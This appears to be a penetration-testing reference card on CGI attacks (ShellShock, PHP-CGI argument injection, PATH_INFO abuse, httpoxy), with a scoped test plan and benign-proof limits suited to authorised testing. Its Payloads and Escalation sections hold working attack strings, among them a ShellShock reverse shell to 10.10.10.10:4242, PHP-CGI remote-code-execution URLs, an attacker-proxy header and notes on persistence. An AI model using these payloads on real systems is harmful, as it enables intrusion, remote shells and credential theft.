# CGI Pentesting (ShellShock, PHP-CGI argument injection, httpoxy)

`network-services-pentesting/pentesting-web/cgi.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/cgi.md)

> CGI maps request data into environment variables and argv, enabling ShellShock env-var command injection, PHP-CGI argument injection to RCE/source disclosure, PATH_INFO abuse, centralized-dispatcher handler injection, and httpoxy outbound-proxy hijack.

## Fire when you see (fingerprints)
- /cgi-bin/, /cgi-sys/ directories; *.cgi, *.pl, *.sh, *.py extensions
- Old Apache + mod_cgi with a cgi folder
- Centralized CGI dispatcher endpoints e.g. /cgi-bin/cstecgi.cgi with topicurl=<handler> selector
- PHP reachable via CGI handler, especially XAMPP for Windows (CVE-2024-4577)
- PHP version <5.3.12 / <5.4.2 (CVE-2012-1823/2311) or pre-8.1.30/8.2.24/8.3.12
- Accessing .php with no query '=' returns odd behavior; /index.php?-s dumps source
- PHP 'Security Alert!' response on direct cgi/php invocation (cgi.force_redirect)
- App performs server-side outbound HTTP (update checks, webhooks, avatar fetch, SSO helpers)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a CGI execution surface exists on ANY in-scope host — a `/cgi-bin/`·`/cgi-sys/` dir or `*.cgi/*.pl/*.sh/*.py` reachable, OR PHP served through a CGI/FastCGI handler (not plain php-fpm behind the exact-match verb dispatcher) · *expect:* a cgi path returns 200/403, or a phpinfo/`Server API` banner shows `CGI`/`cgi-fcgi` · *→* pass: P1 · fail: an nginx + php-fpm form-encoded verb-dispatcher only, no CGI handler → class not present, record refute and stop.
- [P0.2] establish controlled account + proxy on; operator fires each staged rung manually, low-volume (no-automated-abuse floor). *floor:* any RCE rung proves execution with BENIGN markers only (`id`/`whoami`/`hostname`, OOB DNS token) — scope forbids exfiltration, reverse shells and file-write on prod. Capture a clean baseline of the candidate request.

**P1 · Surface mapping**
- [P1.1] classic CGI locations/extensions swept across all in-scope non-CDN-fronted origins + a separate staff/admin portal + its staging host and admin entrypoint + public subdomains (origin-direct where the CDN 302s a lifted session).
- [P1.2] per-host PHP fingerprint — `Server API`, exact version, `cgi.force_redirect`, httpoxy-mitigation state — leveraging any known phpinfo exposure on the admin host and a `display_errors=On` leak on a staging host.
- [P1.3] server-side outbound-fetch flows for httpoxy: avatar/image fetch, a third-party analytics tag, a mail-provider webhook, social-login/SSO helpers, payment-provider IPN/webhook config saves — anywhere the app makes an outbound HTTP call in-session.
- [P1.4] the form-encoded verb-dispatcher itself (exact-match, NOT a cgi argv router) — flag only verbs that could shell out or touch files (e.g. an invoice-download, report, or contact action).

**P2 · Detection probes**
- [P2.1] *trigger:* a bash-backed cgi script from P1.1 · *do:* reflected ShellShock canary via UA/Cookie (use the `() { :; }; echo` probes in Payloads) · *expect:* canary string echoed in body, or a 500 the script throws on the injected env-var · *→* pass: P3 · fail: no cgi / no echo → refute ShellShock.
- [P2.2] *trigger:* PHP reachable as CGI without a `=` query param · *do:* fire the `?-s` source canary + the `%AD` best-fit (CVE-2024-4577) + `%A8` quote-smuggle canaries (see Payloads) · *expect:* app source or `phpinfo()` renders · *→* pass: P3 · fail: if the target's PHP is past the 8.1.30/8.2.24/8.3.12 complete-fix baselines → expected patched, refute.
- [P2.3] *do:* send `Proxy: http://OOB:8080` on a P1.3 outbound flow, watch the OOB listener · *expect:* inbound connection from an origin IP · *→* pass: P3 · fail: no callback (PHP SAPI strips `HTTP_PROXY` since 5.x) → refute unless a library reads `getenv('HTTP_PROXY')` directly.
- [P2.4] *do:* append extra path + encoded separators to any script/.php (`/x.php/test`, `/%2e%2e/`, `/.//admin`, `/;id`) · *expect:* different content/auth decision vs baseline, or a file-open error leaking a `/var/www/…` translated path · *→* pass: P3 · fail: byte-identical to baseline → refute PATH_INFO abuse.

**P3 · Confirmation**
- [P3.1] *do:* re-run the single fired probe as baseline vs one-changed-variable (injected header / `-d` arg / extra path) side-by-side · *expect:* unambiguous, repeatable delta — ShellShock marker executed, source/`phpinfo` rendered, OOB callback lands, or translated-path leak reproduces · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* whichever RCE path confirmed (ShellShock env-injection or PHP-CGI `auto_prepend_file=php://input` with body `<?php system('id');?>`, see Payloads) → execute ONE benign marker · *expect:* `uid=`/hostname in response · *→* STOP at marker. *floor:* no reverse shell / metasploit / init.d file-write on prod.
- [P4.2] *do:* httpoxy — reroute ONE in-session internal subrequest through the OOB proxy to prove hijack · *expect:* the app's outbound request arrives at your host · *→* STOP. *floor:* do not harvest the credentials/tokens it carries — one rerouting proof only.

**P5 · Escalation & chaining**
- [P5.1] source disclosure (`?-s`) → read minimal config to confirm the RCE ceiling and pivot: chain `command-injection.md` where a verb concatenates into a shell, `ssrf.md` for httpoxy internal-redirect reach, `apache.md`/`9000-pentesting-fastcgi.md` if the handler is Apache-CGI/FPM. *floor:* dispatcher validator-bypass → `/etc/init.d/S99rc` persistence is ⛔ reference-only on a live prod host — study, never stage.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline + modified req/resp, the single changed variable, before/after, OOB-listener log, and per-host PHP version/SAPI banner; screenshot/HAR + video (program prefers video). Run the 8-gate. Severity = demonstrated ceiling (RCE only if a marker actually executed); record the target's patched PHP version as the reason any PHP-CGI rung is a refute, not an omission.

**P7 · Write-back**
- record per sub-technique (ShellShock / PHP-CGI / httpoxy / PATH_INFO) confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory. Refutes are first-class — they stop the next session re-firing patched PHP-CGI and no-cgi-bin ground.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** on a clean-context replay, a benign read-only command marker is returned OR a unique-token OOB callback lands from an origin IP — never a bare 500 or a canary string merely echoed without execution. ShellShock: `() { :; }; echo <token>` returns `<token>` in the body (bash ran), or blind `/bin/bash -c "sleep <n>"` gives a repeatable timing delta vs baseline; PHP-CGI (CVE-2012-1823 / `%AD` CVE-2024-4577): body `<?php system('id');?>` via `-d auto_prepend_file=php://input` returns `uid=…` or renders `phpinfo()`; `?-s` / `%A8-s%A8` renders application source; dispatcher `topicurl=<h>&…=;id;` returns `uid=`; httpoxy `Proxy: http://<oob>` lands an inbound request from an origin IP.
- **Success shapes:** Linux `uid=`/`gid=`/hostname from `id`/`whoami`; Windows `nt authority\…`/`systeminfo` on a Windows PHP-CGI path (CVE-2024-4577, code pages 932/936/950); source or `phpinfo()` render for `?-s`/`%A8-s%A8`; DNS/HTTP token for blind ShellShock and for httpoxy egress; PATH_INFO — a translated `/var/www/…` path leak or a content/auth decision that differs from baseline. Reject: a 500 the script throws, or the canary present in HTML without execution.
- **Benign proof (floor):** one read-only marker (`id`/`whoami`/`hostname`) or one OOB token, then STOP — no reverse shell, no `auto_prepend_file` file-write, ⛔ no `/etc/init.d/S99rc` persistence, and on httpoxy one rerouting proof only (never harvest the tokens it carries). if the target's PHP is past the 8.1.30/8.2.24/8.3.12 complete-fix baselines ⇒ PHP-CGI rungs are expected-patched (a logged refute, not an omission).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — unauth RCE (ShellShock env-injection or PHP-CGI argument injection) executing a marker on an origin host; httpoxy outbound hijack and PATH_INFO disclosure sit lower until reach is shown.
- **Fallback:** clean deterministic oracle (benign command-marker output, or a unique-token OOB callback for the blind / httpoxy paths).

**Dedup:** per-input · key = {sub-technique × the exact script / php entrypoint / `topicurl` handler / outbound-fetch flow} — ShellShock per cgi script, PHP-CGI per entrypoint, dispatcher per handler, httpoxy per flow, each its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- nmap --script=http-shellshock --script-args uri=/cgi-bin/admin.cgi
- Reflected ShellShock: curl -H 'User-Agent: () { :; }; echo VULNERABLE' then grep response
- Blind ShellShock: sleep-based or ping/web callback with tcpdump monitoring
- nikto -C all tests every CGI directory
- PHP-CGI source canary: /index.php?-s reveals source code
- CVE-2024-4577 test: POST body <?php phpinfo();?> with ?%ADd+allow_url_include... and check for phpinfo render
- Quote-smuggling canary (CP437): /index.php?%A8-s%A8
- cgi.force_redirect test: compare direct call with and without 'Redirect-Status: 1' header (Security Alert! -> normal = signal)
- httpoxy: send 'Proxy: http://ATTACKER:8080' header, watch for outbound connection to your host
- Fuzz extra path data after script name to detect PATH_INFO handling differences


## Exploitation
- ShellShock via any header mapped to env var (User-Agent, Cookie, Referer): () { :;}; <cmd> -> bind/reverse shell
- Upload interpreter script into CGI-enabled dir with .cgi name + executable bit, request over HTTP
- PHP-CGI (CVE-2012-1823): /?-d allow_url_include=1 -d auto_prepend_file=php://input with PHP in request body = RCE
- Windows PHP-CGI (CVE-2024-4577): soft-hyphen %AD best-fit converts to '-' bypassing 2012-1823 fix
- Post-fix quote-smuggling (OEM code page e.g. 437): %A8 becomes '"' recreating -s option
- cgi.force_redirect bypass: attacker Redirect-Status header -> HTTP_REDIRECT_STATUS satisfies redirect check -> possible file inclusion via controlled SCRIPT_FILENAME
- PATH_INFO abuse: extra path used as router/file-selector/shell-concat (dot segments, encoded slashes, ;id)
- Centralized dispatcher: argv option injection (param=-n), parameter-to-shell (;id;), validator bypass -> arbitrary file write
- httpoxy: HTTP_PROXY env collision reroutes app/library outbound requests through attacker proxy -> steal internal traffic/credentials/tokens


## Escalation
- ShellShock echo-reflection -> blind sleep -> reverse shell -> metasploit multi/http/apache_mod_cgi_bash_env_exec
- PHP source disclosure (?-s) -> full RCE via auto_prepend_file=php://input
- httpoxy outbound hijack -> steal internal HTTP credentials/tokens, redirect internal subrequests (SSRF-like)
- Dispatcher validator bypass -> write /etc/init.d/S99rc for persistence/boot execution


## Bypasses
- %AD soft-hyphen best-fit conversion bypasses CVE-2012-1823 '-' protection on Windows (code pages 932/936/950)
- %A8 quote smuggling on OEM-ACP code page 437 bypasses the soft-hyphen fix
- Redirect-Status request header bypasses cgi.force_redirect gate
- Weak dispatcher validators often miss leading hyphen '-' for argv injection
- Unsetting $_SERVER['HTTP_PROXY'] insufficient if lib reads getenv('HTTP_PROXY')


## Payloads
```
User-Agent: () { :; }; echo "VULNERABLE TO SHELLSHOCK"
Cookie: () { :;}; /bin/bash -i >& /dev/tcp/10.10.10.10/4242 0>&1
curl --data-binary "<?php system('cat /flag.txt') ?>" "http://t/?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input"
http://target/test.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input (CVE-2024-4577)
http://target/index.php?%A8-s%A8
topicurl=setEasyMeshAgentCfg&agentName=;id;
Proxy: http://ATTACKER:8080
```


## Tools
- nmap http-shellshock
- nikto -C all
- shellshocker.py (liamim/shellshocker)
- metasploit multi/http/apache_mod_cgi_bash_env_exec
- curl
- Burp Hackvertor (urlencode)


## Notes
- CGI is an interface not a language; server config (not filename) decides execution
- CVE-2012-1823/2311 require accessing PHP file without a conventional '=' query param
- Complete PHP fix baselines: 8.1.30, 8.2.24, 8.3.12 (first fixes 8.1.29/8.2.20/8.3.8 were bypassed)
- httpoxy historically hit CGI PHP, Python CGI, Go net/http/cgi
- CVE-2014-6271 (ShellShock) + related Bash env-var function-definition flaws


## Related
- apache.md
- 9000-pentesting-fastcgi.md
- command-injection.md
